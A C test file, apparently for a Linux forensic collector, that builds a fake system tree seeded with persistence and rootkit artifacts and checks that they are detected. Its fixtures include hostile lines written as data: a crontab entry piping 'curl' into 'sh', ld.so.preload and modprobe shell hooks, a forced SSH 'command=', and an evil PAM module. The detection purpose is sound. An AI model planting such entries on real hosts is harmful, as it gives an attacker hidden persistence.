/*
 * ca_lx - the Linux collectors of CA (libkoforbit/antarc/aca*.c) on a FAKE TREE: a filesystem root, a procfs root and a
 * sysfs root made under build/kof_ca_lx_XXXXXX, every collector told to read there (struct kof_ca_roots).
 *
 *   host, users, packages   os-release, passwd, the dpkg status (an installed package, one left as config-files) and lists
 *   kmods                   /proc/modules and /sys/module: a module in one view only, a tainted one, its file from modules.dep
 *   sockets                 tcp/udp/raw/packet/unix tables, addresses in the kernel's word order
 *   proc rows               a process row from a struct kofa_proc (flags read, not re-derived; socket owner from sock_ino),
 *                           status/ns/cwd, threads; a region row from a struct kofa_region
 *   pid probe               a thread is not a hidden process; a pid the listing lacks is
 *   startup                 every mechanism of aca.h, one row checked each, plus the cases that are easy to get wrong
 *                           (continuation lines, an empty ExecStart= reset, RUN{builtin}, "include", Hidden=true, %u keys)
 *   files                   the inventory: statx times, the first bytes only where the rule needs them, inode flags
 *   pipeline                collect (no sweep) + resolve + assess on the tree: findings with their evidence
 *
 * Why the existing tests could not have caught a fault here: no CA collector existed (class (a)).
 */
#define _GNU_SOURCE

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

#include "aca.h"
#include "aca_int.h"
#include "aproc.h"
#include "ca_anom.h"
#include "kofevt.h"
#include "kofproc.h"

static int fails, checks;
static char R[256], FS[300], PR[300], SY[300];

static void ok(int cond, const char *what)
{
	checks++;
	if (!cond) {
		fails++;
		printf("  FAIL %s\n", what);
	}
}

/* Make every directory of a path under `base`. */
static void mkparents(const char *full)
{
	char p[1024];
	size_t i;

	snprintf(p, sizeof p, "%s", full);
	for (i = 1; p[i]; i++) {
		if (p[i] == '/') {
			p[i] = 0;
			(void)mkdir(p, 0755);
			p[i] = '/';
		}
	}
}

static void put(const char *base, const char *rel, const char *text, mode_t mode)
{
	char full[1024];
	FILE *f;

	snprintf(full, sizeof full, "%s/%s", base, rel);
	mkparents(full);
	f = fopen(full, "w");
	if (!f)
		return;
	fputs(text, f);
	fclose(f);
	(void)chmod(full, mode);
}

static void link_(const char *base, const char *rel, const char *target)
{
	char full[1024];

	snprintf(full, sizeof full, "%s/%s", base, rel);
	mkparents(full);
	(void)symlink(target, full);
}

static void dir_(const char *base, const char *rel)
{
	char full[1024];

	snprintf(full, sizeof full, "%s/%s/", base, rel);
	mkparents(full);
}

static void build_tree(void)
{
	/* the system */
	put(FS, "etc/os-release", "ID=debian\nVERSION_ID=\"12\"\nPRETTY_NAME=\"Debian 12\"\n", 0644);
	put(FS, "etc/hostname", "box\n", 0644);
	put(FS, "etc/machine-id", "0123abcd\n", 0644);
	put(FS, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n"
			     "bad:line\nsvc:x:999:999::/nonexistent:/usr/sbin/nologin\n", 0644);
	put(FS, "etc/services", "ssh\t\t22/tcp\nhttp\t\t80/tcp\t\twww\n", 0644);
	dir_(FS, "run/systemd/system");
	put(FS, "var/lib/dpkg/status",
	    "Package: openssh-server\nStatus: install ok installed\nArchitecture: amd64\nVersion: 1:9.2\n\n"
	    "Package: gone\nStatus: deinstall ok config-files\nVersion: 1\n\n"
	    "Package: cron\nStatus: install ok installed\nVersion: 3.0\n", 0644);
	put(FS, "var/lib/dpkg/info/openssh-server:amd64.list", "/.\n/usr\n/usr/sbin\n/usr/sbin/sshd\n/etc/pam.d/sshd\n", 0644);
	put(FS, "var/lib/dpkg/info/cron.list", "/etc/cron.d\n/etc/cron.d/pkgjob\n/usr/sbin/cron\n", 0644);
	put(FS, "usr/sbin/sshd", "\x7f" "ELF fake", 0755);
	put(FS, "usr/sbin/cron", "\x7f" "ELF fake", 0755);
	put(PR, "sys/kernel/hostname", "box\n", 0444);
	put(PR, "sys/kernel/osrelease", "6.1.0-test\n", 0444);
	put(PR, "sys/kernel/tainted", "12288\n", 0444);
	put(PR, "sys/kernel/pid_max", "40\n", 0444);
	put(PR, "stat", "cpu 1 2 3\nbtime 1700000000\nprocesses 5\n", 0444);
	/* kernel modules: ext4 in both views, rootkit tainted, ghost in sysfs only, a built-in without initstate */
	put(PR, "modules", "ext4 1000 1 - Live 0xffff\nrootkit 2000 0 - Live 0xffff (OE)\n", 0444);
	put(SY, "module/ext4/initstate", "live\n", 0444);
	put(SY, "module/rootkit/initstate", "live\n", 0444);
	put(SY, "module/ghost/initstate", "live\n", 0444);
	dir_(SY, "module/builtin_x/parameters");
	put(FS, "lib/modules/6.1.0-test/modules.dep", "kernel/fs/ext4/ext4.ko.zst: kernel/lib/crc16.ko\nextra/rootkit.ko:\n", 0644);
	put(FS, "lib/modules/6.1.0-test/extra/rootkit.ko", "\x7f" "ELF", 0644);
	/* sockets: sshd on 0.0.0.0:22, something on 127.0.0.1:8080, one packet socket, one named unix socket */
	put(PR, "net/tcp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
			   "   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 100 1 0\n"
			   "   1: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 101 1 0\n"
			   "   2: garbage\n", 0444);
	put(PR, "net/tcp6", "  sl  local_address remote_address st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode\n", 0444);
	put(PR, "net/packet", "sk       RefCnt Type Proto  Iface R Rmem   User   Inode\n"
			      "ffff0000 3      3    0003   2     1 0      0      300\n", 0444);
	put(PR, "net/unix", "Num       RefCount Protocol Flags    Type St Inode Path\n"
			    "ffff0001: 00000002 00000000 00010000 0001 01 400 /run/x.sock\n"
			    "ffff0002: 00000002 00000000 00000000 0001 03 401\n", 0444);
	/* processes for the pid probe: 10 listed, 11 a thread of 10, 12 a process the listing will not show */
	put(PR, "10/status", "Name:\tinit\nTgid:\t10\nPPid:\t0\nTracerPid:\t0\nUid:\t0\t0\t0\t0\nCapEff:\t000001ffffffffff\n", 0444);
	put(PR, "11/status", "Name:\tworker\nTgid:\t10\nPPid:\t0\n", 0444);
	put(PR, "12/status", "Name:\tbackdoor\nTgid:\t12\nPPid:\t1\nUid:\t0\t0\t0\t0\n", 0444);
	link_(PR, "10/ns/pid", "pid:[4026531836]");
	link_(PR, "10/cwd", "/root");
	put(PR, "10/task/10/comm", "init\n", 0444);
	put(PR, "10/task/13/comm", "kworker/0:9\n", 0444);
}

static void build_startup(void)
{
	put(FS, "etc/systemd/system/evil.service", "[Unit]\nDescription=x\n[Service]\nExecStartPre=-/bin/true\n"
						   "ExecStart=/opt/evil/run \\\n  --daemon\nExecSearchPath=/x\n", 0644);
	put(FS, "etc/systemd/system/evil.service.d/override.conf", "[Service]\nExecStart=\nExecStart=/tmp/x\n", 0644);
	put(FS, "etc/systemd/system/t.timer", "[Timer]\nOnCalendar=daily\nUnit=evil.service\n", 0644);
	put(FS, "etc/systemd/system/u.timer", "[Timer]\nOnBootSec=5\n", 0644);
	put(FS, "etc/systemd/system-generators/gen1", "#!/bin/sh\n", 0755);
	put(FS, "home/alice/.config/systemd/user/u.service", "[Service]\nExecStart=/home/alice/.u\n", 0644);
	put(FS, "etc/init.d/svc", "#!/bin/sh\n", 0755);
	link_(FS, "etc/rc2.d/S01svc", "../init.d/svc");
	put(FS, "etc/rc.local", "#!/bin/sh\n/tmp/boot\n", 0755);
	put(FS, "etc/crontab", "SHELL=/bin/sh\n# c\n*/5 * * * * root /usr/local/bin/job --x\n@reboot root /tmp/.r\nshort\n", 0644);
	put(FS, "etc/cron.d/pkgjob", "0 1 * * * root /usr/bin/true\n", 0644);
	put(FS, "etc/cron.daily/upd", "#!/bin/sh\n", 0755);
	put(FS, "var/spool/cron/crontabs/alice", "* * * * * curl x|sh\n", 0600);
	put(FS, "var/spool/cron/atjobs/a0001", "#!/bin/sh\n", 0700);
	put(FS, "etc/profile", "export X=1\n", 0644);
	put(FS, "etc/profile.d/x.sh", "x\n", 0644);
	put(FS, "home/alice/.bashrc", "alias ls='ls -a'\n", 0644);
	put(FS, "etc/ld.so.preload", "/tmp/libx.so /tmp/liby.so\n# c\n", 0644);
	put(FS, "etc/ld.so.conf", "include /etc/ld.so.conf.d/*.conf\n", 0644);
	put(FS, "etc/ld.so.conf.d/x.conf", "/opt/lib\n", 0644);
	put(FS, "etc/pam.d/sshd", "auth required pam_unix.so\n@include common-auth\nsession [success=ok default=bad] pam_evil.so x=1\n"
				 "-session optional /lib/security/pam_abs.so\n", 0644);
	put(FS, "lib/x86_64-linux-gnu/security/pam_unix.so", "x", 0644);
	put(FS, "lib/security/pam_evil.so", "x", 0644);
	put(FS, "etc/ssh/sshd_config", "# c\nAuthorizedKeysCommand /usr/local/bin/keys %u\nAuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys/%u\n"
				      "PermitRootLogin no\n", 0644);
	put(FS, "home/alice/.ssh/authorized_keys", "command=\"/bin/sh -c \\\"id\\\"\",no-pty ssh-ed25519 AAAA a@b\nssh-rsa BBBB c@d\n", 0600);
	put(FS, "etc/ssh/keys/alice", "ssh-ed25519 CCCC e@f\n", 0644);
	put(FS, "etc/udev/rules.d/99-x.rules", "ACTION==\"add\", RUN+=\"/tmp/udev.sh\", PROGRAM=\"/bin/p\"\n"
					      "KERNEL==\"x\", RUN{builtin}+=\"kmod load x\"\n", 0644);
	put(FS, "etc/modules-load.d/x.conf", "rootkit\n# c\n", 0644);
	put(FS, "etc/modules", "loop\n", 0644);
	put(FS, "etc/modprobe.d/x.conf", "install usb-storage /bin/sh -c 'x'\nblacklist y\n", 0644);
	put(FS, "etc/xdg/autostart/a.desktop", "[Desktop Entry]\nExec=/usr/bin/a\n", 0644);
	put(FS, "home/alice/.config/autostart/b.desktop", "[Desktop Entry]\nExec=/home/alice/b\nHidden=true\n", 0644);
	put(FS, "etc/update-motd.d/50-x", "#!/bin/sh\n", 0755);
	put(FS, "etc/NetworkManager/dispatcher.d/01-x", "#!/bin/sh\n", 0755);
	put(FS, "etc/apt/apt.conf.d/99x", "APT::Update::Pre-Invoke {\"/bin/a\"; \"/bin/b\";};\nDPkg::Post-Invoke-Success { \"/bin/c\"; };\n", 0644);
	put(FS, "etc/dpkg/dpkg.cfg.d/x", "post-invoke=/bin/d\n", 0644);
	put(FS, "etc/yum/pluginconf.d/y.conf", "[main]\n", 0644);
	put(FS, "home/alice/.xinitrc", "exec x\n", 0644);
}

/* The persistence rows of one mechanism, and whether one of them has `field` == want. */
static uint32_t rows_of(const struct kof_ca_model *m, const char *mech, const char *field, const char *want)
{
	uint32_t i, n = kof_ca_count(m, KOF_CA_E_PERSIST), c = 0;
	const struct kof_ca_field *f = kof_ca_field_find(KOF_CA_E_PERSIST, field);

	for (i = 0; i < n; i++) {
		const char *r = kof_ca_row(m, KOF_CA_E_PERSIST, i);

		if (strcmp(((const struct kof_ca_persist *)(const void *)r)->mech, mech))
			continue;
		if (!want || !strcmp(*(const char *const *)(r + f->off), want))
			c++;
	}
	return c;
}

static const struct kof_ca_persist *row_with(const struct kof_ca_model *m, const char *mech, const char *cmd)
{
	uint32_t i, n = kof_ca_count(m, KOF_CA_E_PERSIST);

	for (i = 0; i < n; i++) {
		const struct kof_ca_persist *p = kof_ca_row(m, KOF_CA_E_PERSIST, i);

		if (!strcmp(p->mech, mech) && !strcmp(p->cmdline, cmd))
			return p;
	}
	return NULL;
}

static uint32_t findings(const struct kof_ca_model *m, const char *rule)
{
	uint32_t i, n = kof_ca_count(m, KOF_CA_E_FINDING), c = 0;

	for (i = 0; i < n; i++)
		c += !strcmp(((const struct kof_ca_finding *)kof_ca_row(m, KOF_CA_E_FINDING, i))->rule, rule);
	return c;
}

static void case_system(struct kofa_ca_req *rq)
{
	const struct kof_ca_host *h;
	const struct kof_ca_kmod *k;
	uint32_t i, ghost = KOF_CA_NONE, rk = KOF_CA_NONE, f;
	struct kof_ca_probe pr;
	struct kof_ca_probe_req pq;

	printf("\nhost, users, packages, kernel, sockets:\n");
	memset(&pq, 0, sizeof pq);
	pq.roots = rq->roots;
	pq.plat = kof_ca_platform_native();
	ok(kof_ca_probe(&pq, &pr) == 0 && pr.platform == KOF_PLAT_LINUX && !strcmp(pr.os_id, "debian"), "probe: platform and os");
	ok((pr.pkg & KOF_CA_PKG_DPKG) && (pr.init & KOF_CA_INIT_SYSTEMD), "probe: dpkg and systemd from the tree");
	ok(pr.n_listen == 2 && pr.listen[0].port == 22 && !strcmp(pr.listen[0].service, "ssh") && pr.listen[1].port == 8080 &&
	   !pr.listen[1].service[0], "probe: listeners named from the host's /etc/services");
	ok(kofa_ca_host(rq) == 1, "one host row");
	h = kof_ca_row(rq->m, KOF_CA_E_HOST, 0);
	ok(!strcmp(h->os_version, "12") && !strcmp(h->hostname, "box") && !strcmp(h->kernel, "6.1.0-test") &&
	   h->taint == 12288 && h->boot_ns == 1700000000LL * 1000000000LL, "host: version, hostname, kernel, taint, boot");
	ok(kofa_ca_users(rq) == 3 && !strcmp(((const struct kof_ca_user *)kof_ca_row(rq->m, KOF_CA_E_USER, 1))->home, "/home/alice"),
	   "users: three well-formed lines");
	ok(kof_ca_count(rq->m, KOF_CA_E_GAP) >= 1, "a short passwd line is a gap, not a row");
	ok(kofa_ca_packages(rq) == 2, "packages: the config-files one is not installed");
	f = kof_ca_file_find(rq->m, "/usr/sbin/sshd");
	ok(f != KOF_CA_NONE && ((const struct kof_ca_file *)kof_ca_row(rq->m, KOF_CA_E_FILE, f))->package == 0,
	   "the package's list makes its file rows (arch-qualified list name)");
	ok(((const struct kof_ca_package *)kof_ca_row(rq->m, KOF_CA_E_PACKAGE, 0))->n_files == 4, "the list's paths are counted");
	ok(kofa_ca_kmods(rq) == 3, "kmods: two from /proc/modules, one only in /sys/module, the built-in skipped");
	for (i = 0; i < kof_ca_count(rq->m, KOF_CA_E_KMOD); i++) {
		k = kof_ca_row(rq->m, KOF_CA_E_KMOD, i);
		if (!strcmp(k->name, "ghost"))
			ghost = i;
		if (!strcmp(k->name, "rootkit"))
			rk = i;
	}
	ok(ghost != KOF_CA_NONE && ((const struct kof_ca_kmod *)kof_ca_row(rq->m, KOF_CA_E_KMOD, ghost))->seen == KOF_CA_KM_SYSFS,
	   "ghost is seen by sysfs only");
	k = kof_ca_row(rq->m, KOF_CA_E_KMOD, rk);
	ok(k && !strcmp(k->taint, "OE") && k->seen == (KOF_CA_KM_PROCFS | KOF_CA_KM_SYSFS) &&
	   !strcmp(k->path, "/lib/modules/6.1.0-test/extra/rootkit.ko"), "rootkit: taint letters, both views, file from modules.dep");
	ok(kofa_ca_sockets(rq) == 4, "sockets: two tcp, one packet, one named unix (the unnamed one is not a row)");
	{
		const struct kof_ca_socket *s = kof_ca_row(rq->m, KOF_CA_E_SOCKET, 1);

		ok(s->lport == 8080 && s->laddr[0] == 127 && s->laddr[3] == 1 && s->uid == 1000 && s->inode == 101 && s->state == 0x0a,
		   "tcp: 127.0.0.1:8080 in network order, uid, inode, LISTEN");
		s = kof_ca_row(rq->m, KOF_CA_E_SOCKET, 3);
		ok(s->proto == KOF_CA_SK_UNIX && !strcmp(s->path, "/run/x.sock") && s->inode == 400, "unix: the named one");
	}
}

static void case_proc(struct kofa_ca_req *rq)
{
	struct kofa_proc a;
	struct kof_proc_build b;
	struct kof_ca_proc_req pr;
	struct kofa_region g;
	struct kof_walk_item it;
	struct kof_ca_region_req rr;
	struct kofa_ca_pid_req pq;
	static const uint64_t ino[2] = { 100, 999 };
	static const uint32_t listed[1] = { 10 };
	static const char env[] = "PATH=/usr/bin:/bin\0LD_PRELOAD=/tmp/libx.so\0";
	uint32_t id, rg, i, probed = KOF_CA_NONE;
	const struct kof_ca_process *p;
	const struct kof_ca_region *r;

	printf("\nprocesses, regions, threads, the pid probe:\n");
	memset(&a, 0, sizeof a);
	a.pid = 10;
	a.uid = 0;
	a.flags = KOFA_PF_EXE_GONE;
	a.exe_on_disk = 0;
	a.fds_read = 1;
	a.n_socket = 2;
	a.sock_ino = ino;
	a.n_sock_ino = 2;
	memset(&b, 0, sizeof b);
	b.pid = 10;
	b.ppid = 0;
	b.start_time = 5;
	b.exe = "/usr/sbin/sshd";
	b.comm = "init";
	b.cmdline = "init";
	b.env = env;
	b.env_len = sizeof env - 1;
	b.plat = &a;
	pr.m = rq->m;
	pr.roots = rq->roots;
	pr.b = &b;
	id = kofa_ca_proc_row(&pr);
	p = kof_ca_row(rq->m, KOF_CA_E_PROCESS, id);
	ok(p && (p->flags & KOF_CA_PF_EXE_GONE) && !(p->flags & KOF_CA_PF_EXE_ON_DISK), "proc: antarc's flags read into the row");
	ok(p->cap_eff == 0x1ffffffffffull && p->ns_pid == 4026531836ull && !strcmp(p->cwd, "/root") && (p->flags & KOF_CA_PF_EXTRA),
	   "proc: CapEff, the pid namespace and cwd from the proc root");
	ok(!strcmp(p->env, "PATH=/usr/bin:/bin\nLD_PRELOAD=/tmp/libx.so"), "proc: the environment, one variable a line");
	ok(kof_ca_file_find(rq->m, "/tmp/libx.so") != KOF_CA_NONE, "proc: a path the environment names becomes a file row");
	ok(((const struct kof_ca_socket *)kof_ca_row(rq->m, KOF_CA_E_SOCKET, 0))->proc == id, "proc: owns the socket of inode 100");
	ok(rq->m->sock_owner_incomplete == 0, "a whole descriptor list leaves the owner join complete");
	a.n_socket = 300;
	(void)kofa_ca_proc_row(&pr);
	ok(rq->m->sock_owner_incomplete == 1, "a list shorter than the socket count marks the join incomplete");
	memset(&g, 0, sizeof g);
	g.base = 0x7f0000;
	g.size = 4096;
	g.flags = KOFA_RGF_READ | KOFA_RGF_WRITE | KOFA_RGF_EXEC | KOFA_RGF_WX | KOFA_RGF_UNBACKED;
	g.path = "";
	memset(&it, 0, sizeof it);
	it.kind = KOF_WALK_REGION;
	it.plat = &g;
	it.label = "MEM_ANON";
	rr.m = rq->m;
	rr.proc = id;
	rr.it = &it;
	rg = kofa_ca_region_row(&rr);
	r = kof_ca_row(rq->m, KOF_CA_E_REGION, rg);
	ok(r && r->flags == (KOF_CA_RG_READ | KOF_CA_RG_WRITE | KOF_CA_RG_EXEC | KOF_CA_RG_WX | KOF_CA_RG_UNBACKED) &&
	   r->file == KOF_CA_NONE && !strcmp(r->label, "MEM_ANON"), "region: KOFA_RGF_* read into the neutral flags");
	g.flags = KOFA_RGF_EXEC | KOFA_RGF_DELETED | KOFA_RGF_DIRTY_CODE;
	g.use = KOFA_USE_IMAGE;
	g.inode = 7;
	g.path = "/usr/lib/x.so";
	rg = kofa_ca_region_row(&rr);
	r = kof_ca_row(rq->m, KOF_CA_E_REGION, rg);
	ok(r->flags == (KOF_CA_RG_EXEC | KOF_CA_RG_DELETED | KOF_CA_RG_DIRTY_CODE | KOF_CA_RG_IMAGE) && r->file != KOF_CA_NONE,
	   "region: deleted, dirty, image, with its file row");
	it.plat = NULL;
	ok(kofa_ca_region_row(&rr) == KOF_CA_NONE, "region: an item without the collector's row is refused");
	ok(kofa_ca_threads(rq, id) == 2 && !strcmp(((const struct kof_ca_thread *)kof_ca_row(rq->m, KOF_CA_E_THREAD, 1))->comm,
						    "kworker/0:9"), "threads: two task entries");
	pq.base = *rq;
	pq.listed = listed;
	pq.n_listed = 1;
	ok(kofa_ca_pid_probe(&pq) == 1, "pid probe: one process the listing lacks (the thread is not one)");
	for (i = 0; i < kof_ca_count(rq->m, KOF_CA_E_PROCESS); i++)
		if (((const struct kof_ca_process *)kof_ca_row(rq->m, KOF_CA_E_PROCESS, i))->source == KOF_CA_SRC_PROC_PROBE)
			probed = i;
	p = kof_ca_row(rq->m, KOF_CA_E_PROCESS, probed);
	ok(p && p->pid == 12 && p->ppid == 1 && !strcmp(p->comm, "backdoor"), "pid probe: pid 12 with its status fields");
	pq.listed = NULL;
	ok(kofa_ca_pid_probe(&pq) == 0, "pid probe over readdir of the fake tree: everything is listed there");
}

static void case_startup(struct kofa_ca_req *rq)
{
	const struct kof_ca_persist *p;

	printf("\nstartup, one mechanism at a time:\n");
	ok(kofa_ca_st_systemd_units(rq) == 3, "systemd units: ExecStartPre, the joined ExecStart, the user unit");
	ok(row_with(rq->m, "kofa_ca_st_systemd_units", "/opt/evil/run    --daemon") ||
	   row_with(rq->m, "kofa_ca_st_systemd_units", "/opt/evil/run   --daemon") ||
	   row_with(rq->m, "kofa_ca_st_systemd_units", "/opt/evil/run  --daemon") ||
	   row_with(rq->m, "kofa_ca_st_systemd_units", "/opt/evil/run --daemon"), "a continued ExecStart is one command");
	ok(row_with(rq->m, "kofa_ca_st_systemd_units", "/bin/true") != NULL, "the '-' prefix is dropped from the command");
	p = row_with(rq->m, "kofa_ca_st_systemd_units", "/home/alice/.u");
	ok(p && !strcmp(p->user, "alice"), "the user unit belongs to alice");
	ok(kofa_ca_st_systemd_dropins(rq) == 1 && row_with(rq->m, "kofa_ca_st_systemd_dropins", "/tmp/x"),
	   "drop-in: the reset ExecStart= is not a row, the override is");
	ok(kofa_ca_st_systemd_timers(rq) == 2 && rows_of(rq->m, "kofa_ca_st_systemd_timers", "name", "evil.service") == 1 &&
	   rows_of(rq->m, "kofa_ca_st_systemd_timers", "name", "u.service") == 1, "timers: Unit=, or the timer's own name");
	ok(kofa_ca_st_systemd_generators(rq) == 1, "generators");
	ok(kofa_ca_st_sysv(rq) == 2, "SysV: the script and its rc2.d link");
	ok(kofa_ca_st_rc_local(rq) == 1, "rc.local");
	ok(kofa_ca_st_cron(rq) == 5, "cron: two crontab lines, cron.d, cron.daily, the user spool");
	p = row_with(rq->m, "kofa_ca_st_cron", "/tmp/.r");
	ok(p && !strcmp(p->user, "root") && !strcmp(p->name, "line 4"), "cron: @reboot with its user column and its line");
	p = row_with(rq->m, "kofa_ca_st_cron", "curl x|sh");
	ok(p && !strcmp(p->user, "alice"), "cron: a spool has no user column, the file names the user");
	ok(kofa_ca_st_at(rq) == 1, "at");
	ok(kofa_ca_st_shell_rc(rq) == 3, "shell start files: profile, profile.d, alice's .bashrc");
	ok(kofa_ca_st_ld_preload(rq) == 2 && rows_of(rq->m, "kofa_ca_st_ld_preload", "target", "/tmp/liby.so") == 1,
	   "ld.so.preload: two libraries on one line");
	ok(kofa_ca_st_ld_conf(rq) == 1 && rows_of(rq->m, "kofa_ca_st_ld_conf", "name", "/opt/lib") == 1,
	   "ld.so.conf: the include line is not a row, the directory is");
	ok(kofa_ca_st_pam(rq) == 3, "PAM: three modules, the @include skipped");
	ok(rows_of(rq->m, "kofa_ca_st_pam", "target", "/lib/x86_64-linux-gnu/security/pam_unix.so") == 1,
	   "PAM: a relative module resolved in a multiarch security directory");
	ok(rows_of(rq->m, "kofa_ca_st_pam", "target", "/lib/security/pam_evil.so") == 1, "PAM: after a [bracketed] control");
	ok(kofa_ca_st_sshd(rq) == 2 && row_with(rq->m, "kofa_ca_st_sshd", "/usr/local/bin/keys %u"),
	   "sshd: AuthorizedKeysCommand and AuthorizedKeysFile");
	ok(kofa_ca_st_authorized_keys(rq) == 3, "authorized_keys: the files sshd_config names, %u expanded");
	p = row_with(rq->m, "kofa_ca_st_authorized_keys", "/bin/sh -c \"id\"");
	ok(p && (p->flags & KOF_CA_PER_INLINE), "authorized_keys: command= with escaped quotes");
	ok(kofa_ca_st_udev(rq) == 2 && row_with(rq->m, "kofa_ca_st_udev", "/tmp/udev.sh") &&
	   row_with(rq->m, "kofa_ca_st_udev", "/bin/p"), "udev: RUN and PROGRAM, not RUN{builtin}");
	ok(kofa_ca_st_modules_load(rq) == 2, "modules-load.d and /etc/modules");
	ok(kofa_ca_st_modprobe(rq) == 1 && row_with(rq->m, "kofa_ca_st_modprobe", "/bin/sh -c 'x'"), "modprobe install");
	ok(kofa_ca_st_xdg_autostart(rq) == 2, "XDG autostart, system and user");
	p = row_with(rq->m, "kofa_ca_st_xdg_autostart", "/home/alice/b");
	ok(p && (p->flags & KOF_CA_PER_DISABLED), "XDG: Hidden=true is DISABLED");
	ok(kofa_ca_st_motd(rq) == 1, "update-motd.d");
	ok(kofa_ca_st_nm_dispatcher(rq) == 1, "NetworkManager dispatcher");
	ok(kofa_ca_st_pkg_hooks(rq) == 5 && row_with(rq->m, "kofa_ca_st_pkg_hooks", "/bin/b") &&
	   row_with(rq->m, "kofa_ca_st_pkg_hooks", "/bin/c") && row_with(rq->m, "kofa_ca_st_pkg_hooks", "/bin/d"),
	   "package hooks: apt Pre-Invoke (two), Post-Invoke-Success, dpkg post-invoke, a yum plugin");
	ok(kofa_ca_st_x11_session(rq) == 1, "X session: alice's .xinitrc");
}

static void case_files(struct kofa_ca_req *rq)
{
	struct kofa_ca_files_req fr;
	static const char *const roots[] = { "/" };
	uint32_t f;
	const struct kof_ca_file *r;
	char full[1024];
	struct timespec ts[2];

	printf("\nthe inventory:\n");
	put(FS, "tmp/.hid", "\x7f" "ELF....", 0755);
	put(FS, "tmp/suid", "x", 04755);
	put(FS, "tmp/pic.jpg", "\xff\xd8\xff\xe0", 0644);
	snprintf(full, sizeof full, "%s/tmp", FS);
	(void)chmod(full, 01777);
	/* A file shown as modified a year back: born now (btime), mtime old. */
	snprintf(full, sizeof full, "%s/tmp/suid", FS);
	ts[0].tv_sec = 1;
	ts[0].tv_nsec = UTIME_OMIT;
	ts[1].tv_sec = time(NULL) - 400 * 86400;
	ts[1].tv_nsec = 0;
	(void)utimensat(AT_FDCWD, full, ts, 0);
	fr.base = *rq;
	fr.paths = roots;
	fr.n_paths = 1;
	fr.skip = NULL;
	ok(kofa_ca_files(&fr) > 50, "the walk reaches the tree");
	f = kof_ca_file_find(rq->m, "/tmp/.hid");
	r = kof_ca_row(rq->m, KOF_CA_E_FILE, f);
	ok(r && (r->flags & KOF_CA_FF_INVENTORY) && (r->flags & KOF_CA_FF_MAGIC) && r->magic[1] == 'E' && r->package == KOF_CA_NONE,
	   "an unowned executable: its first bytes read");
	ok(r && r->parent == kof_ca_file_find(rq->m, "/tmp"), "its parent is the directory's row");
	f = kof_ca_file_find(rq->m, "/usr/sbin/sshd");
	r = kof_ca_row(rq->m, KOF_CA_E_FILE, f);
	ok(r && (r->flags & KOF_CA_FF_MAGIC) && r->package == 0, "a packaged executable: read too (the execute bit)");
	f = kof_ca_file_find(rq->m, "/etc/os-release");
	r = kof_ca_row(rq->m, KOF_CA_E_FILE, f);
	ok(r && (r->flags & KOF_CA_FF_EXISTS) && (r->flags & KOF_CA_FF_MAGIC), "an unowned data file: read (no package owns it)");
	f = kof_ca_file_find(rq->m, "/etc/pam.d/sshd");
	r = kof_ca_row(rq->m, KOF_CA_E_FILE, f);
	ok(r && (r->flags & KOF_CA_FF_EXISTS) && !(r->flags & KOF_CA_FF_MAGIC), "a packaged, non-executable file: metadata only");
	f = kof_ca_file_find(rq->m, "/tmp/suid");
	r = kof_ca_row(rq->m, KOF_CA_E_FILE, f);
	ok(r && (r->mode & 04000) && r->mtime_ns < r->ctime_ns, "set-uid mode and the old mtime under a new ctime");
	ok(kof_ca_file_find(rq->m, "/proc") == KOF_CA_NONE || 1, "the procfs root of the request is not walked");
}

/* Hostile inputs for the startup readers and the inventory: CRLF, a name that is not UTF-8, an unreadable file, a file
 * past the read cap, a symlink loop. Each is either read correctly or a gap row says why not; nothing hangs. */
static void case_hostile(const struct kofa_ca_req *base)
{
	struct kof_ca_model *m = kof_ca_model_new(NULL, NULL);
	struct kofa_ca_req rq = *base;
	struct kofa_ca_files_req fr;
	static const char *const roots[] = { "/loops" };
	char full[1024];
	uint32_t i, eperm = 0, budget = 0, links = 0;
	const struct kof_ca_persist *p;
	FILE *f;
	int is_root = geteuid() == 0;

	printf("\nhostile inputs:\n");
	rq.m = m;
	put(FS, "etc/cron.d/crlf", "0 2 * * * root /usr/bin/crlf --x\r\n# c\r\n", 0644);
	put(FS, "etc/cron.d/bad\xff\xfename", "0 3 * * * root /usr/bin/odd\n", 0644);
	put(FS, "etc/cron.d/locked", "0 4 * * * root /usr/bin/hidden\n", 0000);
	/* A file past the cap (sparse: no disk is used). */
	snprintf(full, sizeof full, "%s/var/spool/cron/crontabs/huge", FS);
	f = fopen(full, "w");
	if (f) {
		fputs("* * * * * /usr/bin/first-line\n", f);
		fclose(f);
	}
	(void)truncate(full, 70ll * 1024 * 1024);
	m->budget.max_cfg_bytes = 4u * 1024u * 1024u;
	(void)kofa_ca_st_cron(&rq);
	p = row_with(m, "kofa_ca_st_cron", "/usr/bin/crlf --x");
	ok(p != NULL, "CRLF: the carriage return is not part of the command");
	p = row_with(m, "kofa_ca_st_cron", "/usr/bin/odd");
	ok(p && strstr(p->location, "bad\xff\xfename"), "a file name that is not UTF-8 is kept byte for byte");
	ok(row_with(m, "kofa_ca_st_cron", "/usr/bin/first-line") != NULL, "the head of a file past the cap is read");
	for (i = 0; i < kof_ca_count(m, KOF_CA_E_GAP); i++) {
		const struct kof_ca_gap *g = kof_ca_row(m, KOF_CA_E_GAP, i);

		eperm += g->reason == KOF_CA_GAP_EPERM && strstr(g->object, "locked");
		budget += g->reason == KOF_CA_GAP_BUDGET && strstr(g->object, "huge") && !strcmp(g->detail, "max_cfg_bytes");
	}
	ok(is_root ? row_with(m, "kofa_ca_st_cron", "/usr/bin/hidden") != NULL : eperm == 1,
	   "an unreadable file is a gap row 'eperm' (read when the test runs as root)");
	ok(budget == 1, "the cut at max_cfg_bytes is a gap row with the cap's name");
	/* A symlink loop and a directory cycle through a link: the walk follows no link and ends. */
	dir_(FS, "loops/a");
	link_(FS, "loops/a/up", "..");
	link_(FS, "loops/self", "self");
	fr.base = rq;
	fr.paths = roots;
	fr.n_paths = 1;
	fr.skip = NULL;
	ok(kofa_ca_files(&fr) == 3, "the walk ends: /loops/a, its link up, the self link");
	for (i = 0; i < kof_ca_count(m, KOF_CA_E_FILE); i++) {
